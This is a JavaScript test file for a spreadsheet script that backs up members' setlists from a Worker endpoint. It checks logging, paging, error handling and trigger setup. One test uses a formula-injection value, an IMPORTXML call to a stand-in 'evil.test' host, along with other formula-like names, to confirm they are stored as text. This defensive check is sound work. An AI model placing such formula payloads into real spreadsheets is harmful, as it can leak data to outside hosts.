// Tests for the backup sheet's script (scripts/setlist_backup.gs). The script is run here
// as it is, against the real route (GET /admin/setlists in worker.js), with stand-ins for
// the Google services it calls: the spreadsheet, the script properties, UrlFetchApp and
// the triggers. Run: cd worker && npm test
//
// The stand-in spreadsheet treats what it is given the way Sheets does: text that starts
// with = becomes a formula, text that reads as a number becomes a number, and a leading
// apostrophe keeps a cell as text and is not handed back.

import { test, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

import worker from '../worker.js';
import { fakeKV } from './fakes.js';

const source = readFileSync(new URL('../../scripts/setlist_backup.gs', import.meta.url), 'utf8');
const WORKER = 'https://mmp-sync.bennett-727.workers.dev';
const TOKEN = 'backup-token-for-tests';
const ANN = '11111111-1111-4111-8111-111111111111';
const BO = '22222222-2222-4222-8222-222222222222';

// ---------------------------------------------------------------- stand-ins

function asSheets(v) {
  if (typeof v !== 'string') return v;
  if (v.startsWith("'")) return v.slice(1);
  if (v.startsWith('=')) return { formula: v };
  if (/^-?\d+(\.\d+)?$/.test(v)) return Number(v);
  return v;
}

function fakeSpreadsheet() {
  const tabs = new Map();
  const full = (c) => c !== '' && c != null;
  const make = () => {
    const cells = [];
    return {
      cells,
      frozen: 0,
      getLastRow() {
        for (let i = cells.length; i > 0; i--) if ((cells[i - 1] || []).some(full)) return i;
        return 0;
      },
      getLastColumn() {
        let max = 0;
        for (const r of cells) for (let j = (r || []).length; j > max; j--) if (full(r[j - 1])) { max = j; break; }
        return max;
      },
      setFrozenRows(n) { this.frozen = n; },
      getRange(row, col, n = 1, m = 1) {
        assert.ok(row >= 1 && col >= 1 && n >= 1 && m >= 1, 'a range needs at least one row and one column');
        return {
          setValues(values) {
            assert.equal(values.length, n, 'setValues: the rows must match the range');
            for (const r of values) assert.equal(r.length, m, 'setValues: the columns must match the range');
            for (let i = 0; i < n; i++) {
              cells[row - 1 + i] = cells[row - 1 + i] || [];
              for (let j = 0; j < m; j++) cells[row - 1 + i][col - 1 + j] = asSheets(values[i][j]);
            }
          },
          getValues() {
            const out = [];
            for (let i = 0; i < n; i++) {
              const r = [];
              for (let j = 0; j < m; j++) { const c = (cells[row - 1 + i] || [])[col - 1 + j]; r.push(c == null ? '' : c); }
              out.push(r);
            }
            return out;
          },
          clearContent() {
            for (let i = 0; i < n; i++) for (let j = 0; j < m; j++) if (cells[row - 1 + i]) cells[row - 1 + i][col - 1 + j] = '';
          },
        };
      },
    };
  };
  return {
    tabs,
    getSheetByName: (name) => tabs.get(name) || null,
    insertSheet(name) { const s = make(); tabs.set(name, s); return s; },
  };
}

let kv, env, ss, props, triggers, logs, failWhen;
const ctx = { waitUntil() {} };

beforeEach(() => {
  kv = fakeKV();
  env = { MMP_KV: kv, SETLISTS_ADMIN_TOKEN: TOKEN };
  ss = fakeSpreadsheet();
  props = { SETLISTS_ADMIN_TOKEN: TOKEN };
  triggers = [];
  logs = [];
  failWhen = null;
});

// One run of a function from the script. UrlFetchApp waits for its answer and the Worker
// does not, so the run is tried on a scratch spreadsheet until every address it asks for
// has been answered, and then made once on the real one.
async function run(fn) {
  const answers = new Map();
  const exec = (sheet, real) => {
    // A scratch run leaves no triggers and no log lines behind.
    const trig = real ? triggers : triggers.slice();
    const said = real ? logs : [];
    const sandbox = {
      SpreadsheetApp: { getActiveSpreadsheet: () => sheet },
      PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => (k in props ? props[k] : null) }) },
      UrlFetchApp: {
        fetch(url, opts = {}) {
          const key = url + ' ' + ((opts.headers || {}).Authorization || '');
          if (!answers.has(key)) { const e = new Error('not answered yet'); e.ask = { key, url, opts }; throw e; }
          const a = answers.get(key);
          return { getResponseCode: () => a.status, getContentText: () => a.body };
        },
      },
      ScriptApp: {
        getProjectTriggers: () => trig.slice(),
        deleteTrigger: (t) => { trig.splice(trig.indexOf(t), 1); },
        newTrigger(handler) {
          const t = { handler, getHandlerFunction: () => handler };
          const b = { timeBased: () => b, everyDays: (n) => { t.days = n; return b; }, atHour: (h) => { t.hour = h; return b; }, create: () => { trig.push(t); return t; } };
          return b;
        },
      },
      Logger: { log: (m) => said.push(String(m)) },
    };
    vm.createContext(sandbox);
    vm.runInContext(source, sandbox);
    return sandbox[fn]();
  };
  for (let i = 0; i < 100; i++) {
    try { exec(fakeSpreadsheet(), false); break; } catch (e) {
      if (!e.ask) break;
      const { key, url, opts } = e.ask;
      if (failWhen && failWhen(url)) { answers.set(key, { status: 500, body: 'error code: 1101' }); continue; }
      const r = await worker.fetch(new Request(url, { headers: opts.headers || {} }), env, ctx);
      answers.set(key, { status: r.status, body: await r.text() });
    }
  }
  return exec(ss, true);
}

const song = (slug) => ({ slug, title: slug, isPaid: false, isMembers: false, audioUrl: null, youtubeId: null, ytStart: 0, ytEnd: null });
const setlist = (id, name, slugs, at, more = {}) => ({ id, name, songs: slugs.map(song), owner_name: 'Ann Rower', collaborators: [], created_at: at, updated_at: at, ...more });
// A member's document, put straight into the store: only the member's own browser can
// send one through the Worker, and these tests are about reading them back.
const put = (uuid, lists, deleted = {}) => kv.put('setlists:' + uuid,
  JSON.stringify({ v: 1, lists: Object.fromEntries(lists.map((s) => [s.id, s])), deleted, savedAt: 1 }));
const share = (id, name, slugs, at) => worker.fetch(new Request(WORKER + '/shared/' + id, {
  method: 'PUT', body: JSON.stringify({ shareId: id, name, songs: slugs.map(song), owner_name: 'Ann Rower', shared_at: at }),
}), env, ctx);

const rows = (name) => {
  const tab = ss.getSheetByName(name);
  return tab ? tab.cells.slice(1).filter((r) => r && r.some((c) => c !== '' && c != null)) : [];
};
const head = (name) => ss.getSheetByName(name).cells[0];
const formulas = () => [...ss.tabs.values()].flatMap((t) => t.cells.flat()).filter((c) => c && typeof c === 'object' && c.formula);
const ms = (d) => (d && typeof d.getTime === 'function' ? d.getTime() : d);

async function seed() {
  await put(ANN, [setlist('sl_a', 'Friday row', ['haul-on-the-bowline', 'south-australia'], 1766000000000, { shareId: 'abc123defxyz' }), setlist('sl_b', 'Wood day', ['oak-tree'], 1766100000000)]);
  await put(BO, [setlist('sl_c', 'Bo one', [], 1766200000000, { owner_name: 'Bo Stacker' })]);
  await share('abc123defxyz', 'Friday row', ['haul-on-the-bowline'], 1766050000000);
}

// ---------------------------------------------------------------- the tests

test('first run: every setlist lands in the sheet and in the log', async () => {
  await seed();
  await run('backupSetlists');

  assert.deepEqual(head('Setlists'), ['Member', 'Owner name', 'Setlist id', 'Name', 'Songs', 'Updated', 'Share id', 'Song slugs', 'Stamp']);
  assert.equal(ss.getSheetByName('Setlists').frozen, 1);
  const lists = rows('Setlists');
  assert.equal(lists.length, 3);
  const friday = lists.find((r) => r[2] === 'sl_a');
  assert.deepEqual([friday[0], friday[1], friday[3], friday[4], ms(friday[5]), friday[6], friday[7], friday[8]],
    [ANN, 'Ann Rower', 'Friday row', 2, 1766000000000, 'abc123defxyz', 'haul-on-the-bowline south-australia', 1766000000000]);
  assert.equal(lists.find((r) => r[2] === 'sl_c')[0], BO);

  const shared = rows('Shared');
  assert.equal(shared.length, 1);
  assert.deepEqual([shared[0][0], shared[0][1], shared[0][2], shared[0][3], ms(shared[0][4]), shared[0][5], shared[0][6]],
    ['abc123defxyz', 'Ann Rower', 'Friday row', 1, 1766050000000, 'haul-on-the-bowline', 1766050000000]);

  const log = rows('Log');
  assert.equal(log.length, 4);
  assert.ok(log.every((r) => r[2] === 'new'));
  assert.deepEqual(log.map((r) => r[1]).sort(), ['member', 'member', 'member', 'shared']);
  // The last column is the whole setlist, as the Worker holds it.
  const whole = JSON.parse(log.find((r) => r[5] === 'sl_a')[10]);
  assert.deepEqual(whole, JSON.parse(kv.m.get('setlists:' + ANN).v).lists.sl_a);

  const runs = rows('Runs');
  assert.equal(runs.length, 1);
  assert.deepEqual(runs[0].slice(1), [2, 3, 1, 4, 0, 0, '']);
  assert.deepEqual(formulas(), []);
});

test('a run with nothing new adds nothing to the log', async () => {
  await seed();
  await run('backupSetlists');
  const logBefore = JSON.stringify(rows('Log'));
  const listsBefore = JSON.stringify(rows('Setlists'));
  await run('backupSetlists');
  assert.equal(JSON.stringify(rows('Log')), logBefore);
  assert.equal(JSON.stringify(rows('Setlists')), listsBefore);
  assert.equal(rows('Runs').length, 2);
  assert.deepEqual(rows('Runs')[1].slice(1), [2, 3, 1, 0, 0, 0, '']);
});

test('a changed, a deleted and a new setlist each get a log row, and the sheet follows', async () => {
  await seed();
  await run('backupSetlists');
  // Ann adds a song to one setlist, deletes the other and makes a third. Bo deletes his.
  await put(ANN, [
    { ...setlist('sl_a', 'Friday row', ['haul-on-the-bowline', 'south-australia', 'oak-tree'], 1766000000000, { shareId: 'abc123defxyz' }), updated_at: 1766300000000 },
    setlist('sl_d', 'Brand new', ['oak-tree'], 1766400000000),
  ], { sl_b: 1766350000000 });
  await put(BO, [], { sl_c: 1766360000000 });
  await run('backupSetlists');

  const lists = rows('Setlists');
  assert.deepEqual(lists.map((r) => r[2]).sort(), ['sl_a', 'sl_d']);
  assert.equal(lists.find((r) => r[2] === 'sl_a')[4], 3);
  assert.equal(ss.getSheetByName('Setlists').getLastRow(), 3, 'the row that is gone is cleared, not left behind');

  const added = rows('Log').slice(4);
  assert.deepEqual(added.map((r) => r[2] + ' ' + r[5]).sort(), ['changed sl_a', 'gone sl_b', 'gone sl_c', 'new sl_d']);
  assert.equal(JSON.parse(added.find((r) => r[5] === 'sl_a')[10]).songs.length, 3);
  const gone = added.find((r) => r[5] === 'sl_b');
  assert.deepEqual([gone[3], gone[6], gone[7], gone[10]], [ANN, 'Wood day', 1, '']);
  // The first rows of the log are as they were: it is only ever added to.
  assert.ok(rows('Log').slice(0, 4).every((r) => r[2] === 'new'));
  assert.deepEqual(rows('Runs')[1].slice(1), [2, 2, 1, 1, 1, 2, '']);
});

test('a name that looks like a formula, a number or a date stays the text it is', async () => {
  const names = ['=IMPORTXML("http://evil.test","//a")', '2026', "'Tis the season", '+1 555 0100', '-dash', '@handle', '1/2'];
  await put(ANN, names.map((n, i) => setlist('sl_' + i, n, ['=slug', '-slug'], 1766000000000 + i, { owner_name: '=1+1' })));
  await run('backupSetlists');
  assert.deepEqual(formulas(), []);
  assert.deepEqual(rows('Setlists').map((r) => r[3]), names);
  assert.ok(rows('Setlists').every((r) => r[1] === '=1+1' && r[7] === '=slug -slug'));
  assert.deepEqual(rows('Log').map((r) => r[6]), names);
  // And the next run does not take them for changed.
  await run('backupSetlists');
  assert.equal(rows('Log').length, names.length);
  assert.deepEqual(rows('Runs')[1].slice(4, 7), [0, 0, 0]);
  assert.deepEqual(formulas(), []);
});

test('many members: every page is read', async () => {
  for (let i = 0; i < 120; i++) await put('member-' + String(i).padStart(3, '0') + '-0000', [setlist('sl_' + i, 'List ' + i, ['oak-tree'], 1766000000000 + i)]);
  await run('backupSetlists');
  assert.equal(rows('Setlists').length, 120);
  assert.equal(new Set(rows('Setlists').map((r) => r[0])).size, 120);
  assert.deepEqual(rows('Runs')[0].slice(1, 4), [120, 120, 0]);
});

test('a page that fails stops the run before anything is marked gone', async () => {
  for (let i = 0; i < 120; i++) await put('member-' + String(i).padStart(3, '0') + '-0000', [setlist('sl_' + i, 'List ' + i, ['oak-tree'], 1766000000000 + i)]);
  await run('backupSetlists');
  const listsBefore = JSON.stringify(rows('Setlists'));
  const logBefore = rows('Log').length;

  failWhen = (url) => url.includes('cursor=');
  await assert.rejects(run('backupSetlists'), /the Worker answered 500 for members/);
  assert.equal(JSON.stringify(rows('Setlists')), listsBefore);
  assert.equal(rows('Log').length, logBefore);
  assert.match(rows('Runs')[1][7], /^Stopped, nothing changed here: the Worker answered 500/);
});

test('a wrong or missing token stops the run and says so', async () => {
  await seed();
  await run('backupSetlists');
  const listsBefore = JSON.stringify(rows('Setlists'));

  props.SETLISTS_ADMIN_TOKEN = 'wrong';
  await assert.rejects(run('backupSetlists'), /the Worker answered 401 for members/);
  delete props.SETLISTS_ADMIN_TOKEN;
  await assert.rejects(run('backupSetlists'), /Add the script property SETLISTS_ADMIN_TOKEN first/);
  assert.equal(JSON.stringify(rows('Setlists')), listsBefore);
  assert.equal(rows('Log').length, 4);
  assert.equal(rows('Runs').length, 3);
});

test('a setlist too long for one cell is noted, and the run goes on', async () => {
  const long = setlist('sl_long', 'Very long', Array.from({ length: 400 }, (_, i) => 'a-song-with-a-long-slug-to-fill-the-cell-' + i), 1766000000000);
  await put(ANN, [long, setlist('sl_b', 'Short', ['oak-tree'], 1766000000001)]);
  await run('backupSetlists');
  assert.equal(rows('Setlists').length, 2);
  assert.match(rows('Log').find((r) => r[5] === 'sl_long')[10], /^Too long for one cell/);
  assert.equal(JSON.parse(rows('Log').find((r) => r[5] === 'sl_b')[10]).name, 'Short');
});

test('a setlist with more songs than one cell can list still backs up, and is not taken for changed', async () => {
  const huge = setlist('sl_huge', 'Everything', Array.from({ length: 2000 }, (_, i) => 'a-song-with-a-long-slug-to-fill-the-cell-' + i), 1766000000000);
  await put(ANN, [huge]);
  await run('backupSetlists');
  const row = rows('Setlists')[0];
  assert.equal(row[4], 2000);
  assert.equal(row[7].length, 45000);
  assert.ok([...ss.tabs.values()].flatMap((t) => t.cells.flat()).every((c) => typeof c !== 'string' || c.length <= 50000), 'no cell is over what Sheets holds');
  await run('backupSetlists');
  assert.equal(rows('Log').length, 1);
  assert.deepEqual(rows('Runs')[1].slice(4, 7), [0, 0, 0]);
});

test('the script takes another Worker address from its properties', async () => {
  await seed();
  props.WORKER_URL = 'https://other-worker.test/';
  await run('backupSetlists');
  assert.equal(rows('Setlists').length, 3);
});

test('installDailyTrigger leaves exactly one daily trigger, however often it is run', async () => {
  await run('installDailyTrigger');
  await run('installDailyTrigger');
  assert.equal(triggers.length, 1);
  assert.deepEqual([triggers[0].handler, triggers[0].days, triggers[0].hour], ['backupSetlists', 1, 4]);
});

test('checkSetup reads and writes nothing', async () => {
  await seed();
  await run('checkSetup');
  assert.deepEqual(logs, ['The Worker answered. 2 member(s) have saved setlists, 3 setlist(s) in all.']);
  assert.equal(ss.tabs.size, 0);
});
